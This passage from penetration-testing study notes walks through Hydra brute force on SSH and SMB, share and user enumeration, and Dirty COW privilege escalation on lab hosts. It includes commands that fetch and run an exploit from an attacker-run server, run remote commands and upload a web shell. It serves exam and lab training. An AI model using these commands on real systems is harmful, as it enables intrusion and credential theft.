- Five hits, all with different passwords. Password reuse is not
  guaranteed, which is why you try every pair.
- The `hydra.restore` warning means the run was interrupted or stopped
  before the list finished. Resume with `hydra -R` rather than starting
  over.

**Useful variations:**

- Target a non-standard port: add `-s 2222` before the service keyword.
- Try one user against many passwords:
  `hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://10.10.10.5`
- Log in after a hit:
  `ssh sysadmin@192.156.211.3`
- Copy your key to the target after login:
  `ssh-copy-id sysadmin@192.156.211.3`

**Common mistakes and fixes:**

- Running Hydra against a key-only server. Fix: check the banner and try
  one manual login first. If it never asks for a password, stop.
- Using `-t 16` or higher. Fix: keep it at 4. SSH servers and fail2ban
  will ban you.
- Forgetting that the username may be case sensitive. Fix: try both cases
  if the list fails.
- Assuming a hit means root. Fix: log in and run `id`. Most hits are
  normal users, and privilege escalation is the next block.

**Worked example.** You find port 22 on `10.10.10.5` with
`OpenSSH 7.2p2`. You run Hydra with the common lists and get
`student:password1`. You log in with `ssh student@10.10.10.5`, run `id`,
and see `uid=1000(student)`. You are a normal user. You run `sudo -l` and
see that student can run `/usr/bin/find` as root with no password. That is
your escalation path, and it is a GTFOBins entry.

**Lab question angle:** "Find valid SSH credentials." You report the pair
from Hydra. "What is the user's home directory flag?" You log in, `ls
/home/user`, and `cat` the file.

**Why it works and how defenders stop it:** weak passwords plus password
authentication enabled equals a guessable door. Defenders disable password
login, require keys, and rate-limit or ban repeated failures.

**Memory aid:** SSH is slow to guess but worth it, because a login is a
real shell.

### 3.8 Samba and Hydra SMB Brute Force

**In one line:** Samba is Linux's version of SMB on port 445, and it takes
a username and password that Hydra can guess.

**Theory in simple words.** SMB stands for Server Message Block. It is a
network file sharing protocol used to share files and peripherals between
computers on a local network. It uses TCP port 445. Originally it ran on
top of NetBIOS on port 139, and you still see 139 on older hosts.

Samba is the Linux implementation of SMB. It lets Windows machines access
Linux shares and devices, which is why it appears on Linux servers that
sit in mixed networks. From an attacker's view it behaves like SMB: same
port, same authentication model, same tools mostly work.

Samba uses username and password authentication to reach the server or a
share. That makes it a brute-force target, exactly like FTP and SSH. The
notes then name two tools for what comes after: SMBMap and smbclient.

Analogy: SMB is a shared filing cabinet in an office. Samba is the Linux
office that installed the same cabinet so Windows staff can open it. The
lock is still a username and password.

**How it works:**

1. You confirm port 445 is open. Port 139 may also be open on old hosts.
2. You collect usernames. SMB often reveals them through null sessions or
   enumeration.
3. You run Hydra with the `smb` module.
4. Hydra tries each pair. SMB dislikes parallel connections, so it reduces
   the task count itself.
5. A hit gives you a username and password.
6. You enumerate shares with smbmap, then read them with smbclient.

**Hands-on: the command.**

```bash
hydra -l admin \
  -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
  192.56.47.3 smb
```

Part by part:

- `-l admin` is a single username. Lowercase, so one value, not a file.
- `-P` is the password file, 1009 entries.
- `192.56.47.3` is the target.
- `smb` is the service module.
- No `-t` is given. Hydra decides, and for SMB it decides one.

Sample output from the notes:

```text
Hydra v8.8 (c) 2019 by van Hauser/THC
Hydra starting at 2022-01-02 21:57:48
[INFO] Reduced number of tasks to 1 (smb does not like parallel
connections)
[DATA] max 1 task per 1 server, overall 1 task, 1009 login tries
(1:1/p:1009), ~1009 tries per task
[DATA] attacking smb://192.56.47.3:445/
[445][smb] host: 192.56.47.3   login: admin   password: password1
1 of 1 target successfully completed, 1 valid password found
```

How to read it:

- The `[INFO]` line explains why the run is single-threaded. SMB sessions
  interfere with each other when parallel, so Hydra forces one task.
- `1009 login tries (1:1/p:1009)` is one user times 1009 passwords.
- `[445][smb]` confirms the port and protocol.
- `admin:password1` is the hit. A default-looking password on an admin
  account is the most common SMB finding in labs.

**Useful variations:**

- Try a user list instead of one user: replace `-l admin` with `-L
  /usr/share/metasploit-framework/data/wordlists/common_users.txt`. It
  works but is slow, because SMB is single-threaded.
- Try the null session first, before any brute force:
  `smbclient -L //192.56.47.3 -N`. `-N` means no password. If it lists
  shares, you have anonymous access and no guessing is needed.
- Check the SMB version and signing:
  `nmap -p 445 --script smb2-security-mode 192.56.47.3`.

**Common mistakes and fixes:**

- Adding `-t 8` and wondering why it is slow. Fix: SMB ignores it. Accept
  the single task or use a smaller password list.
- Brute forcing before checking anonymous access. Fix: always try `-N`
  first. It costs one command.
- Assuming a hit means file access. Fix: the account may have no share
  permissions. Enumerate with smbmap next.

**Worked example.** You find 445 open on `10.10.10.5`. You try
`smbclient -L //10.10.10.5 -N` and get access denied. You run Hydra with
`-l admin` and the unix password list. You get `admin:password1`. You run
`smbmap -H 10.10.10.5 -u admin -p password1` and see three shares, one
readable. You connect with smbclient and pull a config file.

**Lab question angle:** "Find valid SMB credentials." You report the pair.
"Which share can the user write to?" You answer from the smbmap
permissions column.

**Why it works and how defenders stop it:** SMB accounts often keep
default or simple passwords, and SMB has no built-in lockout. Defenders
disable SMBv1, require signing, enforce strong passwords, and restrict
share permissions to what each user needs.

**Memory aid:** Samba is SMB with a Linux accent. Port 445 either way.

### 3.9 SMBMap: Listing Shares and Permissions

**In one line:** SMBMap logs in with the credentials you found and prints
every share with the access your user has on it.

**Theory in simple words.** Once you have a username and password, you
need to know what that account can reach. SMBMap answers that question in
one command. It connects to the SMB service, authenticates, lists the
shares, and shows a permissions column. It can also list the contents of a
share, download files, upload files, and run commands on the target.

Analogy: SMBMap is the building directory in a lobby. It tells you which
floors your key opens before you walk to any of them.

**How it works:**

1. SMBMap connects to port 445 and negotiates the SMB dialect.
2. It authenticates with the username and password you supply.
3. It asks the server for the share list.
4. For each share it checks what your account can do: read, write, or
   nothing.
5. It prints a table of share name and permissions.

**Hands-on: the command.**

```bash
smbmap -H 192.56.47.3 -u admin -p password1
```

Part by part:

- `smbmap` is the tool. It is a Python script installed on Kali.
- `-H` is the host. It accepts an IP or a hostname.
- `-u` is the username.
- `-p` is the password.

Sample output from the notes:

```text
[+] Finding open SMB ports....
[+] User SMB session establishd on 192.56.47.3...
[+] IP: 192.56.47.3:445        Name: target-1
        Disk                                Permissions
        ----                                -----------
        shawn                               READ, WRITE
        nancy                               READ ONLY
        admin                               READ, WRITE
        IPC$                                NO ACCESS
```

How to read it:

- `[+]` lines are progress. The typo `establishd` is in the tool's own
  output, not a transcription error.
- `Name: target-1` is the NetBIOS name of the host. Useful in a report.
- `Disk` is the share name. `shawn`, `nancy`, and `admin` are user-named
  shares, which usually means personal folders.
- `Permissions` is what your account can do. `READ, WRITE` means you can
  list, download, and upload. `READ ONLY` means download only.
- `IPC$` is the inter-process communication share. It is not a folder of
  files. `NO ACCESS` on it is normal and not a finding.

**Useful variations:**

- List the contents of one share:
  `smbmap -H 192.56.47.3 -u admin -p password1 -r admin`
- Download a file:
  `smbmap -H 192.56.47.3 -u admin -p password1 --download 'admin\flag.txt'`
- Upload a file: add `--upload` and then two paths, local first, remote
  second, both quoted if they contain a backslash.
- Run a command on the target, if the account has the rights:
  `smbmap -H 192.56.47.3 -u admin -p password1 -x 'whoami'`
- Use a domain account: add `-d DOMAIN`.

**Common mistakes and fixes:**

- Forgetting `-u` and `-p` and reading the null-session output as if it
  were authenticated. Fix: always pass the credentials you found.
- Treating `IPC$` as a file share. Fix: skip it. It is for named pipes.
- Missing a share because the name has a space. Fix: quote the share name
  in `-r` and `--download`.
- Assuming READ means every subfolder is readable. Fix: list recursively
  with `-r` and check each level.

**Worked example.** You have `admin:password1` on `10.10.10.5`. You run
smbmap and see `backups READ, WRITE` and `IT READ ONLY`. You list
`backups` with `-r backups` and see `db_backup.sql`. You download it with
`--download`, open it locally, and find a password hash for the web
application. That hash is a new credential, and the chain continues.

**Lab question angle:** "Which SMB share is writable by the admin user?"
You answer from the permissions column. "List the files in the share." You
use `-r` and report the names.

**Why it works and how defenders stop it:** SMB shares are often created
for convenience with broad permissions. Defenders review share ACLs,
remove write access from accounts that only need to read, and disable
anonymous listing.

**Memory aid:** SMBMap is the map: shares on the left, permissions on the
right.

### 3.10 smbclient: Reading and Pulling Files

**In one line:** smbclient gives you an FTP-like prompt inside an SMB
share so you can list, change directory, and download files.

**Theory in simple words.** smbclient is a client that is part of the
Samba software suite. It talks to an SMB server and gives you an interface
similar to the `ftp` program. You can list directories, change into them,
download files from the server, upload files to it, and read directory
information. The notes describe exactly this.

Analogy: smbclient is a remote control for one filing cabinet drawer. You
open the drawer, look at the folders, and take what you need.

**How it works:**

1. You connect with a UNC path: `//host/share`.
2. You authenticate with `-U username` and type the password at the
   prompt.
3. You get an `smb: \>` prompt.
4. You use `dir` to list, `cd` to change directory, `get` to download, and
   `put` to upload.
5. `exit` closes the session.

**Hands-on: the session from the notes.**

```bash
smbclient //192.56.47.3/admin -U admin
```

```text
Enter WORKGROUP\admin's password:
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Sun Jan  2 21:59:05 2022
  ..                                  D        0  Tue Nov 27 19:25:12 2018
  hidden                              D        0  Tue Nov 27 19:25:12 2018

                1981832052 blocks of size 1024. 201827764 blocks available
smb: \> cd hidden\
smb: \hidden\> dir
  .                                   D        0  Tue Nov 27 19:25:12 2018
  ..                                  D        0  Sun Jan  2 21:59:05 2022
  flag.tar.gz                         N      151  Tue Nov 27 19:25:12 2018

                1981832052 blocks of size 1024. 201827760 blocks available
smb: \hidden\> get flag.tar.gz
getting file \hidden\flag.tar.gz of size 151 as flag.tar.gz
smb: \hidden\> exit
```

Part by part:

- `//192.56.47.3/admin` is the UNC path. Two slashes, host, one slash,
  share name.
- `-U admin` is the username. smbclient asks for the password.
- `dir` lists the current directory.
- `cd hidden\` changes into the `hidden` folder. Note the backslash, which
  is the SMB path separator.
- `get flag.tar.gz` downloads the file to your current local directory.
- `exit` leaves the prompt.

How to read the listing:

- `D` means directory. `N` means normal file. Other letters include `A`
  for archive and `H` for hidden.
- The number after the letter is the size in bytes. `151` is a tiny file,
  which is typical for a flag.
- `.` and `..` are the current and parent directories.
- The `blocks of size 1024` line is free space information. Ignore it.

Then, back on Kali, the notes extract and read the file:

```bash
tar xzf flag.tar.gz
cat flag
```

```text
2727069bc058053bd561ce372721c92e
```

`tar xzf` means extract, gzip, file. The flag is the content of the
extracted file.

**Useful variations:**

- List shares without connecting to one:
  `smbclient -L //192.56.47.3 -U admin`
- Anonymous connection: `smbclient //192.56.47.3/admin -N`
- Run commands in one line:
  `smbclient //192.56.47.3/admin -U admin -c 'dir; cd hidden; get flag.tar.gz'`
- Download everything in a folder:
  `smbclient //192.56.47.3/admin -U admin -c 'recurse ON; prompt OFF; mget *'`
- Upload a file: `put /tmp/shell.php shell.php`

**Common mistakes and fixes:**

- Using forward slashes inside the share. Fix: use backslashes for paths
  inside SMB, for example `cd hidden\`.
- Forgetting to extract the archive. Fix: `tar xzf` then `cat`. A `.gz`
  file is not readable as text.
- Downloading to the wrong directory. Fix: run `lpwd` and `lcd` inside
  smbclient to see and change the local directory.
- Assuming the share name is the folder name. Fix: `-L` lists shares. The
  share is what you put after the host.

**Worked example.** You have `admin:password1` on `10.10.10.5`. You
connect to `//10.10.10.5/admin`, run `dir`, see `hidden`, `cd hidden\`,
see `flag.tar.gz`, and `get` it. You exit, run `tar xzf flag.tar.gz`, and
`cat flag`. You have the flag and a note that the `admin` share is
readable by that account.

**Lab question angle:** "What is the flag in the hidden folder of the
admin share?" You connect, `cd hidden\`, `get` the archive, extract, and
`cat`. "Which share holds the flag?" You answer with the share name from
smbmap or `-L`.

**Why it works and how defenders stop it:** shares inherit loose
permissions and users store sensitive files in them. Defenders audit
share contents, remove write access, and enable access-based enumeration
so users only see shares they can open.

**Memory aid:** smbclient is FTP for SMB. `dir`, `cd`, `get`, `exit`.

### 3.11 enum4linux: Users, Groups, and Shares

**In one line:** enum4linux wraps the Samba command-line tools and pulls
users, groups, shares, and password policy out of an SMB service in one
run.

**Theory in simple words.** enum4linux is a script that calls `nmblookup`,
`net`, `rpcclient`, and `smbclient` for you and prints the results in
labelled sections. It is designed to do what the old Windows `enum.exe`
did, plus RID cycling. RID cycling is a technique that guesses relative
identifiers one by one to list accounts the server did not intend to
reveal.

Analogy: instead of asking the receptionist five separate questions, you
hand over one form that asks all five. Same information, one trip.

**How it works:**

1. enum4linux connects to the SMB service and asks for the workgroup or
   domain name.
2. It checks whether a session can be established with the credentials
   you gave.
3. It asks for the domain SID, the unique identifier of the domain.
4. It uses RID cycling to walk through user and group IDs and print the
   names it finds.
5. It prints everything in sections with `=====` separators.

**Hands-on: the command.**

```bash
enum4linux -r -u "admin" -p "password1" demo.ine.local
```

Part by part:

- `enum4linux` is the script. On Kali it is at
  `/usr/bin/enum4linux`.
- `-r` enables RID cycling. Without it you get less user information.
- `-u "admin"` is the username. The quotes are optional but harmless.
- `-p "password1"` is the password.
- `demo.ine.local` is the target. An IP works too.

Sample output from the notes:

```text
Starting enum4linux v0.9.1 on Mon Jul 8 12:46:51 2024

 ==================== ( Target Information ) ====================

Target ........... demo.ine.local
RID Range ........ 500-550,1000-1050
Username ......... 'admin'
Password ......... 'password1'
Known Usernames .. administrator, guest, krbtgt, domain admins,
root, bin, none

 ============ ( Enumerating Workgroup/Domain ) ============

[+] Got domain/workgroup name: RECONLABS

 ==================== ( Session Check ) ====================

[+] Server demo.ine.local allows sessions using username 'admin',
password 'password1'

 =================== ( Getting domain SID ) ===================

Domain Name: RECONLABS
Domain Sid: (NULL SID)

[+] Can't determine if host is part of domain or part of a workgroup

[I] Found new SID:
S-1-5-32

[+] Enumerating users using SID S-1-22-2 and logon username 'admin'

S-1-22-2-1000 Unix Group\admins (Domain Group)
S-1-22-2-1001 Unix Group\Maintainer (Domain Group)
S-1-22-2-1002 Unix Group\Reserved (Domain Group)
S-1-22-2-1003 Unix Group\Testing (Domain Group)

[+] Enumerating users using SID S-1-22-1 and logon username 'admin'

S-1-22-1-1000 Unix User\shawn (Local User)
S-1-22-1-1001 Unix User\jane (Local User)
S-1-22-1-1002 Unix User\nancy (Local User)
S-1-22-1-1003 Unix User\admin (Local User)

[+] Enumerating users using SID S-1-5-32 and logon username 'admin'

S-1-5-32-544 BUILTIN\Administrators (Local Group)
S-1-5-32-545 BUILTIN\Users (Local Group)
```

How to read it:

- `Target Information` repeats your inputs and the RID range. The default
  range is 500-550 and 1000-1050.
- `Got domain/workgroup name: RECONLABS` is the NetBIOS name. It is useful
  for the report and for `-d` on other tools.
- `Session Check` confirms the credentials work over SMB.
- `Domain Sid: (NULL SID)` means the server did not return a domain SID.
  On a Samba standalone server that is normal.
- `S-1-22-2` is the SID prefix for Unix groups. The four groups are
  admins, Maintainer, Reserved, Testing.
- `S-1-22-1` is the SID prefix for Unix users. The four users are shawn,
  jane, nancy, admin. These are real login names.
- `S-1-5-32` is the builtin SID prefix. `544` is Administrators and `545`
  is Users. These are standard groups, not new findings.
- The two identical `Found new SID: S-1-5-32` blocks are in the original
  output. They are not a transcription error.

**Useful variations:**

- Full enumeration in one go: `enum4linux -a demo.ine.local`. The `-a`
  flag runs `-U -S -G -P -r -o -n -i`.
- Users only: `enum4linux -U demo.ine.local`.
- Shares only: `enum4linux -S demo.ine.local`.
- Password policy: `enum4linux -P demo.ine.local`. This tells you the
  lockout threshold, which tells you how hard you can brute force.
- Groups and members: `enum4linux -G demo.ine.local`.
- Custom RID range: `enum4linux -r -R 1000-2000 demo.ine.local`.

**Common mistakes and fixes:**

- Running `-a` and drowning in output. Fix: start with `-U -S` and add
  sections as needed.
- Expecting users without credentials. Fix: some servers allow null
  sessions, most do not. Pass `-u` and `-p` when you have them.
- Confusing `-r` with `-R`. Fix: lowercase `-r` turns RID cycling on.
  Uppercase `-R` sets the range and implies `-r`.
- Reading `(NULL SID)` as a failure. Fix: it only means the server did not
  return a domain SID. The user enumeration below it still worked.

**Worked example.** You have `admin:password1` on `10.10.10.5`. You run
`enum4linux -a 10.10.10.5` and get four users: shawn, jane, nancy, admin.
You now have a username list for SSH and FTP. You run Hydra against SSH
with those four names and a password list, and one of them reuses the SMB
password. That is the value of enumeration: it turns one credential into
several.

**Lab question angle:** "List the users on the SMB server." You answer
with the `Unix User\` lines. "What is the workgroup name?" You answer
`RECONLABS` from the workgroup section. "What is the password policy?"
You run `-P` and report the lockout threshold and minimum length.

**Why it works and how defenders stop it:** SMB exposes more information
than users expect, especially on standalone Samba servers. Defenders
disable null sessions, restrict anonymous enumeration, and keep Samba
patched.

**Memory aid:** enum4linux is one form, five answers: users, groups,
shares, policy, domain.

### 3.12 Linux Kernel Exploitation: The Method

**In one line:** a kernel exploit abuses a bug in the core of the operating
system to run code as root, and the work is mostly finding the right
exploit for the exact kernel version.

**Theory in simple words.** The kernel is the part of the operating system
that talks to hardware and enforces permissions. It sits below every
program, including the web server and your shell. If you can make the
kernel run your code, your code runs with kernel privileges, which means
root. That is why kernel exploits are the highest-value local attack on
Linux.

The notes describe the goal as executing arbitrary code "in order to run
privileged system commands or to obtain a system shell". They also warn
that the process differs by kernel version and distribution. That warning
is the whole difficulty. A kernel exploit is written for a version range.
Run it on the wrong kernel and it crashes the machine, which in an exam is
worse than failing.

The methodology in the notes has two steps: identify kernel
vulnerabilities, then download, compile, and transfer the exploit onto the
target.

Analogy: the kernel is the building's foundation. A kernel exploit is not
picking a lock, it is digging under the wall. It works, but only if you
know exactly what the foundation is made of.

**How it works:**

1. You get a shell as a low-privilege user, often `www-data`.
2. You read the kernel version with `uname -a` or from a Meterpreter
   `sysinfo`.
3. You run a suggester that maps that version to known CVEs.
4. You pick an exploit with high exposure and a matching version range.
5. You download the source, compile it on your machine, and transfer the
   binary to the target.
6. You run it and check `id`.
7. If it fails, you go back to step 3 with the next candidate.

**Hands-on: reading the target from a Meterpreter session.**

The notes show this on page 12. You already have a session, and you need
to know what you are sitting on.

```text
meterpreter > sysinfo
Computer     : 10.10.10.15
OS           : Ubuntu 12.04 (Linux 3.2.0-23-generic)
Architecture : x64
BuildTuple   : i486-linux-musl
Meterpreter  : x86/linux
```

Part by part:

- `Computer` is the hostname or IP the session reports.
- `OS` gives the distribution and the kernel. `Ubuntu 12.04` and
  `3.2.0-23-generic` are the two facts that matter.
- `Architecture : x64` tells you to compile a 64-bit binary.
- `BuildTuple` is how the Meterpreter payload was built. It does not
  describe the target.
- `Meterpreter : x86/linux` is the payload architecture.

Then you confirm who you are and get a real shell:

```text
meterpreter > getuid
Server username: www-data

meterpreter > shell
Process 4113 created.
Channel 3 created.
/bin/bash -i
bash: no job control in this shell
www-data@ubuntu:/tmp$ groups www-data
www-data : www-data
```

How to read it:

- `www-data` is the web server account. Low privilege, no sudo, no home
  directory worth reading.
- `groups www-data` returns only `www-data`. If the account were in
  `sudo` or `adm`, you would have an easier path and would not need a
  kernel exploit.
- `no job control in this shell` is normal for a shell spawned from
  Meterpreter. It means Ctrl+Z and `fg` will not work. It does not block
  anything you need.

**Why kernel 3.2.0-23 matters.** Ubuntu 12.04 shipped in April 2012. A
kernel from that era predates most modern hardening and has a long list of
public local privilege escalation bugs. When you see a kernel this old,
the suggester will return many candidates, and the odds that one works are
high.

**Worked example.** You land as `www-data` on `10.10.10.15`. `sysinfo`
says Ubuntu 12.04 with kernel 3.2.0-23-generic, x64. You write down the
kernel string exactly. You run the suggester from block 3.13. It returns
Dirty COW as highly probable. You use that, and you become root in block
3.14.

**Lab question angle:** "What kernel version is the target running?" You
answer `3.2.0-23-generic` from `uname -a` or `sysinfo`. "What privilege
escalation path applies?" You name the CVE the suggester returned and the
exploit you used.

**Why it works and how defenders stop it:** the kernel is a large C
codebase with a long history of memory-safety bugs, and a local user can
reach many of its interfaces. Defenders patch the kernel, enable
hardening such as SMEP, SMAP, and KASLR, and remove compilers from
production servers.

**Memory aid:** Kernel bug equals root. Version first, exploit second.

### 3.13 linux-exploit-suggester

**In one line:** linux-exploit-suggester reads the kernel version and
prints the public exploits that match it, with a confidence level.

**Theory in simple words.** The tool is a shell script. It collects facts
about the running kernel and compares them to a built-in database of
public Linux kernel exploits. It uses heuristics, which means rules of
thumb rather than certainty, to estimate how exposed the kernel is to each
one. The notes describe it as assessing "the exposure of the given kernel
on every publicly known Linux kernel exploit".

Analogy: a doctor looks at your age, history, and symptoms, then lists the
conditions you are most likely to have. The list is a set of candidates,
not a diagnosis. You still have to test.

**How it works:**

1. The script runs on the target and reads the kernel release, the
   distribution, and the architecture.
2. It compares those values to the version ranges in its database.
3. For each match it prints the CVE, a details link, an exposure rating,
   the affected distributions, and a download URL.
4. You pick the entries marked highly probable first.
5. You download the exploit from the URL and continue with block 3.14.

**Hands-on: getting the script onto the target.**

> **ADDED CONTEXT:** the screenshots show the suggester's output but not
> the commands that produced it. The steps below are the standard way to
> run it. Verify the repository URL before you rely on it.

On Kali, download the script from the project page named in the notes:

```bash
git clone https://github.com/mzet-/linux-exploit-suggester.git
```

Transfer it to the target. If you have a shell, start a web server on Kali
in the folder that holds the script:

```bash
python3 -m http.server 8000
```

On the target, fetch it and run it:

```bash
wget http://10.10.14.2:8000/linux-exploit-suggester.sh
chmod +x linux-exploit-suggester.sh
./linux-exploit-suggester.sh
```

Part by part:

- `git clone` copies the repository to your machine.
- `python3 -m http.server 8000` serves the current folder on port 8000.
- `wget` downloads the file from your Kali box to the target.
- `chmod +x` makes the script executable.
- `./linux-exploit-suggester.sh` runs it. The output is long, so pipe it
  to `less` or redirect it to a file.

**Hands-on: reading the output.**

The notes show this section on page 13:

```text
[+] [CVE-2016-5195] dirtycow

   Details: https://github.com/dirtycow/dirtycow.github.io/wiki
   Exposure: highly probable
   Tags: debian=7|8,RHEL=5{kernel: 2.6.(18|24|33)-*},
   RHEL=6{kernel:2.6.32-*|3.(0|2|6|8|10).*|2.6.33.9-rt31},
   RHEL=7{kernel:3.10.0-*|4.2.0-0.21.el7},[ ubuntu=16.04|14.04|12.04 ]
   Download URL: https://www.exploit-db.com/download/40611
   Comments: For RHEL/CentOS see exact vulnerable versions here

[+] [CVE-2016-5195] dirtycow 2

   Details: https://github.com/dirtycow/dirtycow.github.io/wiki
   Exposure: highly probable
   Tags: debian=7|8,RHEL=5|6|7,[ ubuntu=14.04|12.04 ],
   ubuntu=10.04{kernel:2.6.32-21-generic},
   ubuntu=16.04{kernel:4.4.0-21-generic}
   Download URL: https://www.exploit-db.com/download/40839
   ext-url: https://www.exploit-db.com/download/40847
   Comments: For RHEL/CentOS see exact vulnerable versions here

[+] [CVE-2013-2094] perf_swevent
```

The long tag lines are wrapped here for width. In the original they run
past the right edge of the terminal window.

How to read it:

- `[+]` marks a candidate the script considers relevant.
- `[CVE-2016-5195]` is the identifier. `dirtycow` is the nickname.
- `Details` is the write-up. Read it before you run anything.
- `Exposure: highly probable` is the confidence. It is a heuristic, not a
  guarantee.
- `Tags` lists the distributions and kernel ranges that are affected.
  `ubuntu=12.04` in the first entry matches the target from block 3.12.
- `Download URL` is the Exploit-DB download link. `40611` and `40839` are
  two different implementations of the same bug.
- `ext-url` is an alternate download, here `40847`.
- `Comments` points to vendor advisories with exact version lists.
- The output continues below the window. The notes mark the cut. Scroll or
  redirect to a file to see the rest.

**Useful variations:**

- Save the output for later reading:
  `./linux-exploit-suggester.sh > /tmp/suggester.txt`
- Show only the CVE lines:
  `./linux-exploit-suggester.sh | grep -E "^\[\+\]"`.
- Run it without a shell on the target by copying the kernel string to
  Kali and using the `--kernel` option. Check the script's help for the
  exact flag, because it changes between versions.
- Use `linux-exploit-suggester-2.pl` if the shell version is missing from
  your image. It is a different project with a similar purpose.

**Common mistakes and fixes:**

- Running the script on Kali instead of the target. Fix: it reads the
  local kernel. Run it on the host you want to escalate on.
- Trusting `highly probable` as a guarantee. Fix: read the tags and
  confirm your kernel is inside the range.
- Downloading the exploit on the target when the target has no internet.
  Fix: download on Kali, then transfer.
- Forgetting the architecture. Fix: check `uname -m`. A 32-bit exploit on
  a 64-bit kernel usually fails.

**Worked example.** You run the script on `10.10.10.15`. It prints Dirty
COW twice, with download URLs 40611 and 40839, both marked highly
probable, and both listing Ubuntu 12.04. You pick 40839 because it is the
version that adds a user, which is easier to verify than a file overwrite.
You download it on Kali and move to block 3.14.

**Lab question angle:** "Which kernel exploit applies to this target?" You
name the CVE and the exploit ID from the suggester output. "What is the
download URL?" You read it from the `Download URL` line.

**Why it works and how defenders stop it:** public exploits exist for
almost every kernel bug, and the suggester makes matching trivial.
Defenders patch promptly, because a patched kernel removes the match
entirely.

**Memory aid:** Suggester gives candidates. Tags give the truth.

### 3.14 Dirty COW: Compile and Run

**In one line:** Dirty COW is a race condition that lets a normal user
write to a file they can only read, and the 40839 exploit uses it to add a
root user.

**Theory in simple words.** CVE-2016-5195 is a bug in the Linux kernel's
copy-on-write memory handling. Copy-on-write is an optimisation: when two
processes share memory, the kernel copies a page only when one of them
writes to it. The bug let a process win a race and write into the original
read-only mapping instead of a private copy. The practical result is that
an unprivileged user can modify a file marked read-only, including files
owned by root.

The 40839 exploit uses that to append a new entry to `/etc/passwd`. The
new account is called `firefart`, has UID 0, and has a password you choose
when the exploit runs. Because UID 0 is root, logging in as `firefart`
gives you root.

Analogy: two people share a photocopy of a document. The rule says you
must copy it before you write on it. The bug lets you write on the
original while the other person is reading, so your edit lands in the
master copy.

**How it works:**

1. The exploit backs up `/etc/passwd` to `/tmp/passwd.bak`.
2. It starts two threads that race on the same memory mapping.
3. One thread repeatedly opens `/etc/passwd` read-only. The other writes
   the new user line into the mapping.
4. The kernel writes the change to the real file instead of a private
   copy.
5. The new `firefart` account exists with UID 0 and your chosen password.
6. You log in over SSH or `su` and you are root.

**Hands-on: preparing the source.**

The notes show this on page 14:

```bash
mv 40839.c dirty.c
gcc -pthread dirty.c -o dirty -lcrypt
```

Part by part:

- `mv 40839.c dirty.c` renames the downloaded file. The name does not
  matter to the compiler, but a clear name helps.
- `gcc` is the GNU C compiler.
- `-pthread` links the POSIX threads library. The exploit needs two
  threads, so without this flag it will not compile.
- `dirty.c` is the source file.
- `-o dirty` names the output binary `dirty`.
- `-lcrypt` links the crypt library, which the exploit uses to hash the
  password you type.

The result is a single binary with no dependencies beyond libc, which is
why it transfers cleanly to an old Ubuntu host.

**Hands-on: transferring and running.**

> **ADDED CONTEXT:** the screenshots jump from compiling on Kali to
> logging in on the target. The transfer step is standard and is shown
> here for completeness.

On Kali, serve the binary:

```bash
python3 -m http.server 8000
```

On the target, in `/tmp`:

```bash
wget http://10.10.14.2:8000/dirty
chmod +x dirty
./dirty
```

The exploit asks for a new password for `firefart`. Type one, confirm it,
and wait. It prints progress lines and then a success message. The notes
then show the login:

```bash
ssh firefart@10.10.10.15
```

```text
The authenticity of host '10.10.10.15' can't be established.
ECDSA key fingerprint is SHA256:G8HZXu6SUrixt/obia/CU1TgdJK9JaFKXwulm6uUrbQ.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.10.10.15' (ECDSA) to the list of known hosts.
firefart@10.10.10.15's password:

Welcome to Ubuntu 12.04 LTS (GNU/Linux 3.2.0-23-generic x86_64)
```

How to read it:

- The fingerprint warning appears because this is the first connection
  from this Kali host, or because the host key changed. Type `yes`.
- The password prompt is where you type the password you gave the
  exploit.
- The Ubuntu banner confirms you are on the target.
- Your prompt is now `firefart@ubuntu:~#`. The `#` means root.

**Hands-on: the host key error from the notes.**

Page 15 shows an error before the successful login:

```bash
ssh-keygen -f "/home/kali/.ssh/known_hosts" -R "10.10.10.15"
```

```text
Host key for 10.10.10.15 has changed and you have requested strict
checking.
Host key verification failed.
```

Part by part:

- `ssh-keygen` is the key management tool.
- `-f` names the known_hosts file to edit.
- `-R` removes every key for the host that follows.
- `"10.10.10.15"` is the host to forget.

Why this happens: the target was rebuilt or reverted, so its SSH host key
changed. Your Kali box remembers the old key and refuses to connect,
because a changed key can mean a man-in-the-middle. Removing the old entry
fixes it.

The output confirms the removal:

```text
# Host 10.10.10.15 found: line 6
/home/kali/.ssh/known_hosts updated.
Original contents retained as /home/kali/.ssh/known_hosts.old
```

**Hands-on: the side effect that looks like a failure.**

After login, the notes run:

```bash
sudo apt-get update
```

```text
sudo: unknown user: root
```

This is not a broken exploit. The 40839 version of Dirty COW replaces the
root line in `/etc/passwd` rather than adding a second line. The new line
is `firefart` with UID 0, so the name `root` no longer exists. `sudo`
looks up the name `root` and cannot find it, so it fails. You are still
UID 0. Run `id` to confirm, and use `firefart` for anything that needs a
name.

> **TRAP:** do not "fix" `/etc/passwd` by adding root back while the
> exploit is running. You can lock yourself out. Confirm with `id`, take
> what you need, and revert `/etc/passwd` from `/tmp/passwd.bak` when you
> are done.

**Useful variations:**

- The 40611 version overwrites a read-only file you specify instead of
  adding a user. It is useful for changing a config file, not for a shell.
- The 40847 version is a different implementation with the same effect.
- If SSH is closed, use `su firefart` from your existing shell instead.
- If the exploit fails, check `uname -r`. Dirty COW affects kernels before
  the fix in late 2016. A newer kernel will not work.

**Common mistakes and fixes:**

- Compiling without `-pthread`. Fix: the link step fails with undefined
  thread symbols. Add the flag.
- Compiling without `-lcrypt`. Fix: the link step fails on `crypt`. Add
  the flag.
- Running the binary from a read-only directory. Fix: run it from `/tmp`.
- Forgetting the password you typed. Fix: rerun the exploit. It restores
  the backup first.
- Panicking at `sudo: unknown user: root`. Fix: read the trap above. You
  are root, the name is just gone.

**Worked example.** You have `www-data` on `10.10.10.15`. You download
40839 on Kali, rename it `dirty.c`, compile with
`gcc -pthread dirty.c -o dirty -lcrypt`, serve it, and pull it to `/tmp` on
the target. You run `./dirty`, set the password to `Password123`, and wait
for the success message. You clear the old host key with `ssh-keygen -R`,
log in as `firefart`, run `id`, and see `uid=0(root)`. You read
`/etc/shadow` and take the root hash.

**Lab question angle:** "What is the CVE for Dirty COW?" You answer
CVE-2016-5195. "What user does the 40839 exploit add?" You answer
`firefart`. "What UID does it have?" You answer 0.

**Why it works and how defenders stop it:** a race condition in
